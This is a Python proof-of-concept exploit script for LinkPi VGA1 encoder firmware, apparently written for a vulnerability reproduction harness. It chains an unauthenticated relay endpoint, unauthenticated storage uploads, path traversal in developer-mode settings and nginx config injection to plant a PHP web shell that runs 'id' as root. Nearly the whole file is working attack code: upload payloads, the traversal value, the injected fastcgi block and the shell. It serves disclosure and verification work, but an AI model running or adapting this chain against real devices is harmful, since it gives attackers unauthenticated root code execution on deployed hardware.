#!/usr/bin/env python3
"""VULN-relay-devmode-nginxconf-rce - LinkPi VGA1 20260930 unauthenticated
developer-mode enable + path traversal in mk_nginx_dev.sh -> nginx config
injection -> root RCE.

Root cause chain (all requests unauthenticated, through nginx port 80):

  1. /link/relay.php is an unauthenticated dispatcher for Link\\Ctx\\<Class>::<func>
     (link/webflex/link/relay.php has no session check).
  2. Link\\Ctx\\Conf::updateDeveloperConf($param) (link/ctx/conf.php:343-360)
     writes the attacker-controlled JSON straight into
     /link/script/config/developer.json and, when `enable` is truthy, runs
     exec("/link/script/shell/mk_nginx_dev.sh").
  3. mk_nginx_dev.sh builds paths from `developer.json.current` without any
     validation:
         project_conf_path="/link/script/project/${active_project}/project.json"
         web_root="/link/script/project/${active_project}/${web_dir}"
         nginx_include_path="/link/script/project/${active_project}/${nginx_root}/${nginx_include}"
     `current` = "../../../root/usb/<dir>" escapes /link/script/project to
     /root/usb/<dir> - a directory any unauthenticated client can create and
     populate via relay root/createStorageFolder + /link/upd/uploadStorage.php.
  4. The attacker-controlled project.json supplies `nginx.root` / `nginx.includeFile`.
     mk_nginx_dev.sh embeds `include <path>;` inside a generated server{} block,
     writes it to /usr/nginx/conf/script.conf, copies it to web.conf and runs
     `nginx -s reload`.
  5. The included attacker-uploaded conf adds a location that calls
     fastcgi_pass 127.0.0.1:9000 with SCRIPT_FILENAME pointing at an uploaded
     PHP file under /root/usb/<dir>/w/. php-fpm runs as root (`-R`), so
     GET /<hook>.php executes the uploaded PHP as root.

Chain (every request carries X-Repro-Nonce from environment REPRO_NONCE):
  1. control: GET /dashboard.php                       -> 302 /login.php
  2. control: GET /<hook>.php                          -> 404 (absent before)
  3. relay root/createStorageFolder  x3                -> 创建成功
  4. POST /link/upd/uploadStorage.php (project.json, x.php, x.conf)
  5. trigger-1: relay conf/updateDeveloperConf enable=false -> writes developer.json
     control: GET /<hook>.php still 404 (no nginx change yet)
  6. trigger-2: relay conf/updateDeveloperConf enable=true  -> mk_nginx_dev.sh
     rewrites web.conf + reloads nginx
  7. readback: GET /<hook>.php -> 200, php executed as uid=0(root)

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
"""
import argparse
import json
import os
import secrets
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    """Return (status, headers_dict, body_text). Never raises; no proxy; carries nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


def multipart(fields, files):
    """Build a multipart/form-data body. files = [(field, filename, content_bytes)]."""
    boundary = "----vulprobe%s" % secrets.token_hex(8)
    out = []
    for k, v in fields.items():
        out.append(("--" + boundary + "\r\n").encode())
        out.append(('Content-Disposition: form-data; name="%s"\r\n\r\n' % k).encode())
        out.append(str(v).encode() + b"\r\n")
    for field, filename, content in files:
        out.append(("--" + boundary + "\r\n").encode())
        out.append(('Content-Disposition: form-data; name="%s"; filename="%s"\r\n'
                    % (field, filename)).encode())
        out.append(b"Content-Type: application/octet-stream\r\n\r\n")
        out.append(content + b"\r\n")
    out.append(("--" + boundary + "--\r\n").encode())
    return b"".join(out), "multipart/form-data; boundary=" + boundary


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def relay_call(base, func_path, data):
    payload = json.dumps({"url": func_path, "data": data})
    return http_request(base + "/link/relay.php", method="POST",
                        headers={"Content-Type": "application/json"},
                        data=payload.encode("utf-8"))


def resp_status(body):
    try:
        j = json.loads(body)
    except Exception:
        return "", ""
    if not isinstance(j, dict):
        return "", ""
    return str(j.get("status", "")), str(j.get("msg", ""))


def upload(base, path, filename, content):
    body, ctype = multipart({"path": path}, [("file", filename, content)])
    return http_request(base + "/link/upd/uploadStorage.php", method="POST",
                        headers={"Content-Type": ctype}, data=body)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    probe = "dm_%s" % secrets.token_hex(4)
    hook = "hook_%s.php" % secrets.token_hex(4)
    checks = Checks()
    evidence_parts = []

    rv = nonce() or "NONCE"
    project_json = json.dumps({
        "projectName": "dmprobe",
        "config": {"root": "c"},
        "web": {"root": "w", "entryPage": "index.php"},
        "nginx": {"root": "n", "includeFile": "x.conf"},
    }).encode("utf-8")
    hook_php = ('<?php echo "DEVMODE_%s|REMOTE=".$_SERVER["REMOTE_ADDR"]."|".shell_exec("id"); ?>'
                % rv).encode("utf-8")
    include_conf = (
        "location = /%s {\n"
        "    fastcgi_pass 127.0.0.1:9000;\n"
        "    fastcgi_param SCRIPT_FILENAME /root/usb/%s/w/%s;\n"
        "    fastcgi_param REQUEST_METHOD $request_method;\n"
        "    fastcgi_param QUERY_STRING $query_string;\n"
        "    fastcgi_param CONTENT_TYPE $content_type;\n"
        "    fastcgi_param CONTENT_LENGTH $content_length;\n"
        "    fastcgi_param REQUEST_URI $request_uri;\n"
        "    fastcgi_param SERVER_PROTOCOL $server_protocol;\n"
        "    fastcgi_param GATEWAY_INTERFACE CGI/1.1;\n"
        "    fastcgi_param REMOTE_ADDR $remote_addr;\n"
        "}\n" % (hook, probe, hook)
    ).encode("utf-8")

    # 1. control: the web UI is session gated
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php -> 302 login.php (UI is session gated)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # 2. control: the hook path is absent before the trigger
    st, _, _ = http_request(base + "/" + hook)
    checks.add("control: GET /%s -> 404 before trigger" % hook, st == 404, "HTTP %s" % st)

    # 3. unauthenticated relay: create the storage dirs under /root/usb
    ok_dirs = True
    dirs_ev = []
    for d, name in (("", probe), (probe, "w"), (probe, "n")):
        st, _, body = relay_call(base, "root/createStorageFolder", {"dir": d, "name": name})
        stt, msg = resp_status(body)
        dirs_ev.append("%s/%s:%s" % (d, name, stt))
        if not (st == 200 and stt == "success"):
            ok_dirs = False
    checks.add("setup: relay root/createStorageFolder created /root/usb/%s/{w,n} unauthenticated" % probe,
               ok_dirs, "HTTP 200 %s" % ",".join(dirs_ev))

    # 4. unauthenticated uploads: project.json, hook php, nginx include conf
    up_ev = []
    ok_up = True
    for path, name, content in ((probe, "project.json", project_json),
                                (probe + "/w", hook, hook_php),
                                (probe + "/n", "x.conf", include_conf)):
        st, _, body = upload(base, path, name, content)
        stt, msg = resp_status(body)
        up_ev.append("%s/%s:%s" % (path, name, stt))
        if not (st == 200 and stt == "success"):
            ok_up = False
    checks.add("setup: /link/upd/uploadStorage.php stored project.json + hook php + nginx include conf",
               ok_up, "HTTP 200 %s" % ",".join(up_ev))

    # 5. trigger-1: write developer.json (enable=false -> only persists `current`)
    st, _, body = relay_call(base, "conf/updateDeveloperConf",
                             {"current": "../../../root/usb/" + probe, "enable": False})
    stt, msg = resp_status(body)
    checks.add("trigger-1: relay conf/updateDeveloperConf persisted developer.json (enable=false)",
               st == 200 and stt == "success", "HTTP %s status=%r msg=%r" % (st, stt, msg))

    # 5b. control: after developer.json only (no enable), the hook is still absent
    st, _, _ = http_request(base + "/" + hook)
    checks.add("control: GET /%s still 404 after developer.json write (enable=false)" % hook,
               st == 404, "HTTP %s" % st)

    # 6. trigger-2: enable=true -> exec mk_nginx_dev.sh -> web.conf rewritten + reload
    st, _, body = relay_call(base, "conf/updateDeveloperConf",
                             {"current": "../../../root/usb/" + probe, "enable": True})
    stt, msg = resp_status(body)
    checks.add("trigger-2: relay conf/updateDeveloperConf enable=true ran mk_nginx_dev.sh",
               st == 200 and stt == "success", "HTTP %s status=%r msg=%r" % (st, stt, msg))

    # give nginx reload + HK worker respawn a moment
    time.sleep(1.2)

    # 7. readback: the hook runs as root through the injected fastcgi location
    st, _, body = http_request(base + "/" + hook)
    ok = st == 200 and rv in body and "uid=0(root)" in body
    checks.add("readback: GET /%s -> 200, uploaded PHP executed as root via injected nginx fastcgi location" % hook,
               ok, "HTTP %s body[:120]=%r" % (st, body.strip()[:120]))
    if ok:
        evidence_parts.append("GET /%s -> %r" % (hook, body.strip()[:120]))

    # 8. control: the vendor web UI is no longer served (web.conf was replaced by script.conf)
    st, hdrs, _ = http_request(base + "/login.php")
    checks.add("control: GET /login.php after trigger -> no longer 200 (vendor web.conf replaced)",
               st != 200, "HTTP %s" % st)

    # let dumpcap flush the last exchange to disk before repro-verify stops/archives it
    time.sleep(1.2)

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or
               "unauth relay updateDeveloperConf + mk_nginx_dev.sh current traversal rewrote nginx web.conf -> uploaded PHP ran as root")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
